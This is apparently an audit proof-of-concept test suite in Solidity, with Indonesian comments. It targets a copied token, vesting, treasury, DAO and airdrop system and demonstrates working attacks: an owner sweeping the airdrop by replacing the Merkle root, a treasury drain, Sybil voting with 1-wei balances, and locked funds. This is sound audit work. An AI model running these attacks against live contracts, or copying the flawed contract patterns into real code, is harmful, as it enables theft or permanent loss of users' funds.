// SPDX-License-Identifier: MIT

pragma solidity ^0.8.20;

// ============================================================
// POC: ParadiasSupplyChain
// Jalankan: forge test --match-contract ParadiasPoC -vvv
// Butuh: forge-std dan OpenZeppelin Contracts v5
//
// Daftar PoC:
//  POC1: deploy factory asli selalu revert (temuan A / N1)
//  POC2: factory versi minimal-fix, Treasury/DAO/Airdrop bricked (C, V1, #7)
//  POC3: DAO menahan token tanpa jalur keluar (#7)
//  POC4: owner airdrop standalone menyapu saldo via updateMerkleRoot (#6)
//  POC5: whitelist treasury standalone menarik seluruh saldo (#3)
//  POC6: vesting dengan startTime lampau langsung terbuka penuh (#4)
//  POC7: Sybil voting dan executeProposal tanpa efek on-chain (#2, #8)
//  POC8: skala supply (B), 200.000 PSD bukan 200 juta
// ============================================================

import "forge-std/Test.sol";
import "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import "@openzeppelin/contracts/token/ERC20/extensions/ERC20Burnable.sol";
import "@openzeppelin/contracts/access/Ownable.sol";
import "@openzeppelin/contracts/utils/cryptography/MerkleProof.sol";
import "@openzeppelin/contracts/utils/ReentrancyGuard.sol";
import "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";

// ===================== KODE TARGET (SALINAN ASLI) =====================

contract ParadiasToken is ERC20, ERC20Burnable, Ownable {

uint256 public constant MAX_SUPPLY = 200000 * 10 ** 18;
constructor(address initialOwner)
    ERC20("Paradias Supply Chain", "PSD")
    Ownable(initialOwner)
{
    _mint(initialOwner, MAX_SUPPLY);
}
function mint(address to, uint256 amount) external onlyOwner {
    require(totalSupply() + amount <= MAX_SUPPLY, "Exceeds max supply");
    _mint(to, amount);
}
}

contract LinearVesting is Ownable, ReentrancyGuard {

using SafeERC20 for IERC20;
IERC20 public immutable token;
address public immutable beneficiary;
uint256 public immutable startTime;
uint256 public immutable duration;
uint256 public immutable totalAmount;
uint256 public releasedAmount;
event TokensReleased(address indexed beneficiary, uint256 amount);
constructor(
    address _token,
    address _beneficiary,
    uint256 _startTime,
    uint256 _duration,
    uint256 _totalAmount
) Ownable(msg.sender) {
    require(_token != address(0), "Invalid token");
    require(_beneficiary != address(0), "Invalid beneficiary");
    require(_duration > 0, "Duration must be > 0");
    require(_totalAmount > 0, "Total amount must be > 0");
    token = IERC20(_token);
    beneficiary = _beneficiary;
    startTime = _startTime;
    duration = _duration;
    totalAmount = _totalAmount;
    IERC20(_token).transferFrom(msg.sender, address(this), _totalAmount);
}
function releasableAmount() public view returns (uint256) {
    if (block.timestamp < startTime) return 0;
    if (block.timestamp >= startTime + duration) {
        return totalAmount - releasedAmount;
    }
    uint256 elapsed = block.timestamp - startTime;
    uint256 vested = (totalAmount * elapsed) / duration;
    return vested - releasedAmount;
}
function release() external nonReentrant {
    uint256 amount = releasableAmount();
    require(amount > 0, "No tokens to release");
    releasedAmount += amount;
    token.safeTransfer(beneficiary, amount);
    emit TokensReleased(beneficiary, amount);
}
function getVestingInfo() external view returns (
    uint256 total,
    uint256 released,
    uint256 releasable,
    uint256 start,
    uint256 end
) {
    return (totalAmount, releasedAmount, releasableAmount(), startTime, startTime + duration);
}
}

contract Treasury is Ownable, ReentrancyGuard {

using SafeERC20 for IERC20;
IERC20 public immutable token;
mapping(address => bool) public whitelisted;
event WhitelistUpdated(address indexed account, bool status);
event TokensWithdrawn(address indexed to, uint256 amount);
event TokensDeposited(address indexed from, uint256 amount);
constructor(address _token) Ownable(msg.sender) {
    token = IERC20(_token);
    whitelisted[msg.sender] = true;
}
modifier onlyWhitelisted() {
    require(whitelisted[msg.sender], "Not whitelisted");
    _;
}
function deposit(uint256 amount) external nonReentrant {
    require(amount > 0, "Amount must be > 0");
    token.safeTransferFrom(msg.sender, address(this), amount);
    emit TokensDeposited(msg.sender, amount);
}
function withdraw(address to, uint256 amount) external onlyWhitelisted nonReentrant {
    require(to != address(0), "Invalid address");
    require(amount > 0, "Amount must be > 0");
    require(token.balanceOf(address(this)) >= amount, "Insufficient balance");
    token.safeTransfer(to, amount);
    emit TokensWithdrawn(to, amount);
}
function setWhitelist(address account, bool status) external onlyOwner {
    whitelisted[account] = status;
    emit WhitelistUpdated(account, status);
}
function getBalance() external view returns (uint256) {
    return token.balanceOf(address(this));
}
}

contract SimpleDAO is Ownable {

IERC20 public immutable token;
uint256 public proposalCount;
uint256 public votingPeriod;
struct Proposal {
    string description;
    uint256 startTime;
    uint256 endTime;
    uint256 forVotes;
    uint256 againstVotes;
    bool executed;
    mapping(address => bool) hasVoted;
}
mapping(uint256 => Proposal) public proposals;
event ProposalCreated(uint256 indexed proposalId, string description);
event Voted(uint256 indexed proposalId, address indexed voter, bool support);
event ProposalExecuted(uint256 indexed proposalId);
constructor(address _token, uint256 _votingPeriod) Ownable(msg.sender) {
    token = IERC20(_token);
    votingPeriod = _votingPeriod;
}
function createProposal(string memory description) external onlyOwner {
    proposalCount++;
    Proposal storage p = proposals[proposalCount];
    p.description = description;
    p.startTime = block.timestamp;
    p.endTime = block.timestamp + votingPeriod;
    emit ProposalCreated(proposalCount, description);
}
function vote(uint256 proposalId, bool support) external {
    Proposal storage p = proposals[proposalId];
    require(block.timestamp >= p.startTime, "Voting not started");
    require(block.timestamp <= p.endTime, "Voting ended");
    require(!p.hasVoted[msg.sender], "Already voted");
    require(token.balanceOf(msg.sender) > 0, "Must hold tokens to vote");
    p.hasVoted[msg.sender] = true;
    if (support) {
        p.forVotes++;
    } else {
        p.againstVotes++;
    }
    emit Voted(proposalId, msg.sender, support);
}
function executeProposal(uint256 proposalId) external onlyOwner {
    Proposal storage p = proposals[proposalId];
    require(!p.executed, "Already executed");
    require(block.timestamp > p.endTime, "Voting still active");
    require(p.forVotes > p.againstVotes, "Proposal rejected");
    p.executed = true;
    emit ProposalExecuted(proposalId);
}
function getProposal(uint256 proposalId) external view returns (
    string memory description,
    uint256 forVotes,
    uint256 againstVotes,
    bool executed,
    uint256 endTime
) {
    Proposal storage p = proposals[proposalId];
    return (p.description, p.forVotes, p.againstVotes, p.executed, p.endTime);
}
}

contract MerkleAirdrop is Ownable, ReentrancyGuard {

using SafeERC20 for IERC20;
IERC20 public immutable token;
bytes32 public merkleRoot;
mapping(address => bool) public hasClaimed;
event Claimed(address indexed claimant, uint256 amount);
event MerkleRootUpdated(bytes32 newRoot);
constructor(address _token, bytes32 _merkleRoot) Ownable(msg.sender) {
    token = IERC20(_token);
    merkleRoot = _merkleRoot;
}
function updateMerkleRoot(bytes32 _newRoot) external onlyOwner {
    merkleRoot = _newRoot;
    emit MerkleRootUpdated(_newRoot);
}
function claim(uint256 amount, bytes32[] calldata merkleProof) external nonReentrant {
    require(!hasClaimed[msg.sender], "Already claimed");
    require(merkleRoot != bytes32(0), "Merkle root not set");
    bytes32 leaf = keccak256(abi.encodePacked(msg.sender, amount));
    require(MerkleProof.verify(merkleProof, merkleRoot, leaf), "Invalid proof");
    hasClaimed[msg.sender] = true;
    token.safeTransfer(msg.sender, amount);
    emit Claimed(msg.sender, amount);
}
function getClaimableAmount(address account, uint256 amount, bytes32[] calldata merkleProof)
    external view returns (bool)
{
    if (hasClaimed[account]) return false;
    bytes32 leaf = keccak256(abi.encodePacked(account, amount));
    return MerkleProof.verify(merkleProof, merkleRoot, leaf);
}
}

contract ParadiasSupplyChain is Ownable {

ParadiasToken public token;
LinearVesting public vesting;
Treasury public treasury;
SimpleDAO public dao;
MerkleAirdrop public airdrop;
event ContractsDeployed(
    address token,
    address vesting,
    address treasury,
    address dao,
    address airdrop
);
constructor(
    address initialOwner,
    uint256 vestingStartTime,
    uint256 vestingDuration,
    uint256 votingPeriod,
    bytes32 airdropMerkleRoot
) Ownable(initialOwner) {
    token = new ParadiasToken(initialOwner);
    uint256 vestingAmount = (token.MAX_SUPPLY() * 50) / 100;
    token.approve(address(this), vestingAmount);
    vesting = new LinearVesting(
        address(token),
        initialOwner,
        vestingStartTime,
        vestingDuration,
        vestingAmount
    );
    uint256 treasuryAmount = (token.MAX_SUPPLY() * 30) / 100;
    token.transfer(address(this), treasuryAmount);
    treasury = new Treasury(address(token));
    token.approve(address(treasury), treasuryAmount);
    treasury.deposit(treasuryAmount);
    uint256 daoAmount = (token.MAX_SUPPLY() * 10) / 100;
    dao = new SimpleDAO(address(token), votingPeriod);
    token.transfer(address(dao), daoAmount);
    uint256 airdropAmount = (token.MAX_SUPPLY() * 10) / 100;
    airdrop = new MerkleAirdrop(address(token), airdropMerkleRoot);
    token.transfer(address(airdrop), airdropAmount);
    emit ContractsDeployed(
        address(token),
        address(vesting),
        address(treasury),
        address(dao),
        address(airdrop)
    );
}
function getSystemInfo() external view returns (
    uint256 totalSupply,
    uint256 vestingBalance,
    uint256 treasuryBalance,
    uint256 daoBalance,
    uint256 airdropBalance
) {
    return (
        token.totalSupply(),
        token.balanceOf(address(vesting)),
        token.balanceOf(address(treasury)),
        token.balanceOf(address(dao)),
        token.balanceOf(address(airdrop))
    );
}
}

// ===================== HELPER: FACTORY MINIMAL-FIX =====================
// Memperbaiki hanya bug A (supply di-mint ke factory, tanpa vesting)
// supaya efek bug C (owner = factory) bisa didemonstrasikan.
// Sisa 50% (jatah vesting) dikirim ke initialOwner sebagai pengganti.

contract MinimalFixedFactory {

ParadiasToken public token;
Treasury public treasury;
SimpleDAO public dao;
MerkleAirdrop public airdrop;
constructor(address initialOwner, uint256 votingPeriod, bytes32 root) {
    token = new ParadiasToken(address(this));
    uint256 max = token.MAX_SUPPLY();
    treasury = new Treasury(address(token));
    token.approve(address(treasury), (max * 30) / 100);
    treasury.deposit((max * 30) / 100);
    dao = new SimpleDAO(address(token), votingPeriod);
    token.transfer(address(dao), (max * 10) / 100);
    airdrop = new MerkleAirdrop(address(token), root);
    token.transfer(address(airdrop), (max * 10) / 100);
    token.transfer(initialOwner, (max * 50) / 100);
    token.transferOwnership(initialOwner);
}
}

// ===================== TEST =====================

contract ParadiasPoC is Test {

address internal initialOwner = address(0xA11CE);
address internal attacker = address(0xBAD);
address internal alice = address(0xA1);
address internal bob = address(0xB0B);
address internal sybil1 = address(0x5B1);
address internal sybil2 = address(0x5B2);
uint256 internal constant SUPPLY = 200000 * 10 ** 18;
// ------------------------------------------------------------
// POC1: Deploy factory asli selalu revert.
// Token di-mint ke initialOwner, saldo factory 0.
// Vesting menarik token lewat transferFrom tapi allowance
// factory->vesting = 0 (yang di-approve factory->factory).
// ------------------------------------------------------------
function test_POC1_factoryDeployAlwaysReverts() public {
    vm.expectRevert();
    new ParadiasSupplyChain(
        initialOwner,
        block.timestamp,
        365 days,
        3 days,
        bytes32(uint256(1))
    );
}
// ------------------------------------------------------------
// POC2: Jika bug A diperbaiki minimal, owner Treasury, DAO,
// dan Airdrop adalah factory yang tidak punya fungsi forwarding.
// Hasil: 60.000 PSD di Treasury terkunci, DAO tidak bisa dipakai,
// root airdrop tidak bisa diubah. initialOwner tidak berdaya.
// ------------------------------------------------------------
function test_POC2_factoryPathBricksAdmin() public {
    MinimalFixedFactory f = new MinimalFixedFactory(initialOwner, 3 days, bytes32(uint256(1)));
    Treasury t = f.treasury();
    SimpleDAO d = f.dao();
    MerkleAirdrop a = f.airdrop();
    ParadiasToken tok = f.token();
    // Owner modul bukan initialOwner, tapi factory.
    assertEq(t.owner(), address(f));
    assertEq(d.owner(), address(f));
    assertEq(a.owner(), address(f));
    assertEq(tok.owner(), initialOwner);
    // Saldo sesuai alokasi.
    assertEq(tok.balanceOf(address(t)), (SUPPLY * 30) / 100);
    assertEq(tok.balanceOf(address(d)), (SUPPLY * 10) / 100);
    assertEq(tok.balanceOf(address(a)), (SUPPLY * 10) / 100);
    // initialOwner tidak bisa withdraw: whitelist hanya factory.
    vm.prank(initialOwner);
    vm.expectRevert("Not whitelisted");
    t.withdraw(initialOwner, 1 ether);
    // initialOwner tidak bisa memperbaiki whitelist: bukan owner.
    vm.prank(initialOwner);
    vm.expectRevert(abi.encodeWithSelector(Ownable.OwnableUnauthorizedAccount.selector, initialOwner));
    t.setWhitelist(initialOwner, true);
    // Factory sendiri tidak punya fungsi pemanggil withdraw/setWhitelist,
    // jadi tidak ada siapa pun yang bisa menjalankan keduanya.
    // DAO: tidak ada yang bisa membuat proposal.
    vm.prank(initialOwner);
    vm.expectRevert(abi.encodeWithSelector(Ownable.OwnableUnauthorizedAccount.selector, initialOwner));
    d.createProposal("unlock funds");
    // Airdrop: root tidak bisa diubah.
    vm.prank(initialOwner);
    vm.expectRevert(abi.encodeWithSelector(Ownable.OwnableUnauthorizedAccount.selector, initialOwner));
    a.updateMerkleRoot(bytes32(uint256(2)));
    // Total terkunci: Treasury 30% + DAO 10% = 40% supply.
    uint256 locked = tok.balanceOf(address(t)) + tok.balanceOf(address(d));
    assertEq(locked, (SUPPLY * 40) / 100);
}
// ------------------------------------------------------------
// POC3: SimpleDAO tidak punya fungsi untuk mengeluarkan token.
// Bahkan owner (deployer standalone) tidak bisa memindahkan token.
// ------------------------------------------------------------
function test_POC3_daoTokensStuckForever() public {
    ParadiasToken tok = new ParadiasToken(address(this));
    SimpleDAO d = new SimpleDAO(address(tok), 3 days);
    tok.transfer(address(d), 20000 ether);
    assertEq(tok.balanceOf(address(d)), 20000 ether);
    // Coba selector yang lazim: semua revert karena tidak ada fungsinya.
    (bool ok1, ) = address(d).call(abi.encodeWithSignature("transfer(address,uint256)", address(this), 1 ether));
    (bool ok2, ) = address(d).call(abi.encodeWithSignature("withdraw(address,uint256)", address(this), 1 ether));
    (bool ok3, ) = address(d).call(abi.encodeWithSignature("rescueTokens(address,uint256)", address(this), 1 ether));
    (bool ok4, ) = address(d).call(abi.encodeWithSignature("approve(address,uint256)", address(this), 1 ether));
    assertFalse(ok1);
    assertFalse(ok2);
    assertFalse(ok3);
    assertFalse(ok4);
    // Proposal yang lolos pun hanya set flag, tanpa memindahkan token.
    d.createProposal("move funds");
    vm.prank(alice);
    // alice belum punya token, jadi beri 1 wei lalu vote.
    vm.stopPrank();
    tok.transfer(alice, 1);
    vm.prank(alice);
    d.vote(1, true);
    vm.warp(block.timestamp + 3 days + 1);
    d.executeProposal(1);
    assertEq(tok.balanceOf(address(d)), 20000 ether);
}
// ------------------------------------------------------------
// POC4: Deployment standalone. Owner airdrop mengganti root dengan
// leaf miliknya sendiri senilai seluruh saldo, lalu klaim.
// Root satu leaf: proof kosong valid karena root == leaf.
// Dampak maksimum: seluruh saldo airdrop (20.000 PSD).
// ------------------------------------------------------------
function test_POC4_ownerSweepsAirdropViaRootUpdate() public {
    ParadiasToken tok = new ParadiasToken(address(this));
    // Root awal sah: satu leaf untuk alice.
    bytes32 aliceLeaf = keccak256(abi.encodePacked(alice, uint256(100 ether)));
    MerkleAirdrop a = new MerkleAirdrop(address(tok), aliceLeaf);
    tok.transfer(address(a), 20000 ether);
    // address(this) adalah owner dan sekaligus pelaku.
    uint256 stolen = tok.balanceOf(address(a));
    bytes32 evilLeaf = keccak256(abi.encodePacked(address(this), stolen));
    a.updateMerkleRoot(evilLeaf);
    uint256 before = tok.balanceOf(address(this));
    bytes32[] memory emptyProof = new bytes32[](0);
    a.claim(stolen, emptyProof);
    assertEq(tok.balanceOf(address(this)) - before, 20000 ether);
    assertEq(tok.balanceOf(address(a)), 0);
    // Alice yang sah kini tidak bisa klaim: root sudah berubah.
    vm.prank(alice);
    vm.expectRevert("Invalid proof");
    a.claim(100 ether, emptyProof);
}
// ------------------------------------------------------------
// POC5: Deployment standalone. Deployer otomatis masuk whitelist
// dan bisa menarik seluruh saldo Treasury (60.000 PSD).
// ------------------------------------------------------------
function test_POC5_standaloneTreasuryFullDrain() public {
    ParadiasToken tok = new ParadiasToken(address(this));
    Treasury t = new Treasury(address(tok));
    tok.approve(address(t), 60000 ether);
    t.deposit(60000 ether);
    assertEq(t.getBalance(), 60000 ether);
    t.withdraw(attacker, 60000 ether);
    assertEq(tok.balanceOf(attacker), 60000 ether);
    assertEq(t.getBalance(), 0);
}
// ------------------------------------------------------------
// POC6: startTime di masa lampau tidak divalidasi.
// Seluruh jumlah vesting langsung bisa dirilis di blok yang sama.
// ------------------------------------------------------------
function test_POC6_vestingPastStartFullyReleasable() public {
    vm.warp(2_000_000_000);
    ParadiasToken tok = new ParadiasToken(address(this));
    // Prediksi alamat vesting supaya bisa approve sebelum deploy.
    address predicted = vm.computeCreateAddress(address(this), vm.getNonce(address(this)));
    tok.approve(predicted, 100000 ether);
    LinearVesting v = new LinearVesting(
        address(tok),
        alice,
        1, // startTime jauh di masa lalu
        365 days,
        100000 ether
    );
    assertEq(address(v), predicted);
    assertEq(v.releasableAmount(), 100000 ether);
    v.release();
    assertEq(tok.balanceOf(alice), 100000 ether);
}
// ------------------------------------------------------------
// POC7: Sybil voting. Satu pemegang memecah 1 wei ke banyak address,
// tiap address vote. Bobot suara selalu 1, tidak ada quorum,
// tidak ada snapshot. Proposal lolos tanpa efek on-chain.
// ------------------------------------------------------------
function test_POC7_sybilVotingNoQuorumNoSnapshot() public {
    ParadiasToken tok = new ParadiasToken(address(this));
    SimpleDAO d = new SimpleDAO(address(tok), 1 days);
    // Pemegang jujur: alice dan bob punya saldo besar, vote against.
    tok.transfer(alice, 50000 ether);
    tok.transfer(bob, 50000 ether);
    d.createProposal("sybil proposal");
    vm.prank(alice);
    d.vote(1, false);
    vm.prank(bob);
    d.vote(1, false);
    // Penyerang kecil: 1 wei dikirim ke banyak address baru, vote for.
    // Di sini cukup 3 address melawan 2 pemegang besar.
    tok.transfer(sybil1, 1);
    tok.transfer(sybil2, 1);
    tok.transfer(attacker, 1);
    vm.prank(sybil1);
    d.vote(1, true);
    vm.prank(sybil2);
    d.vote(1, true);
    vm.prank(attacker);
    d.vote(1, true);
    (, uint256 forVotes, uint256 againstVotes, , ) = d.getProposal(1);
    assertEq(forVotes, 3);
    assertEq(againstVotes, 2);
    // Reuse satu token: attacker transfer saldo ke address lain, vote lagi.
    // Tidak ada snapshot, jadi balanceOf dicek saat vote.
    address sybil3 = address(0x5B3);
    vm.prank(attacker);
    tok.transfer(sybil3, 1);
    vm.prank(sybil3);
    d.vote(1, true);
    (, forVotes, , , ) = d.getProposal(1);
    assertEq(forVotes, 4);
    // Proposal lolos meski 100.000 PSD vote against, tanpa quorum.
    vm.warp(block.timestamp + 1 days + 1);
    d.executeProposal(1);
    (, , , bool executed, ) = d.getProposal(1);
    assertTrue(executed);
}
// ------------------------------------------------------------
// POC8: Skala supply. MAX_SUPPLY = 200.000 PSD, bukan 200 juta.
// Niat pemilik kode tidak terverifikasi (komentar terpotong).
// ------------------------------------------------------------
function test_POC8_supplyScale() public {
    ParadiasToken tok = new ParadiasToken(address(this));
    assertEq(tok.MAX_SUPPLY(), 200000 * 10 ** 18);
    assertEq((tok.MAX_SUPPLY() * 30) / 100, 60000 * 10 ** 18);
    assertTrue(tok.MAX_SUPPLY() != 200_000_000 * 10 ** 18);
}
}
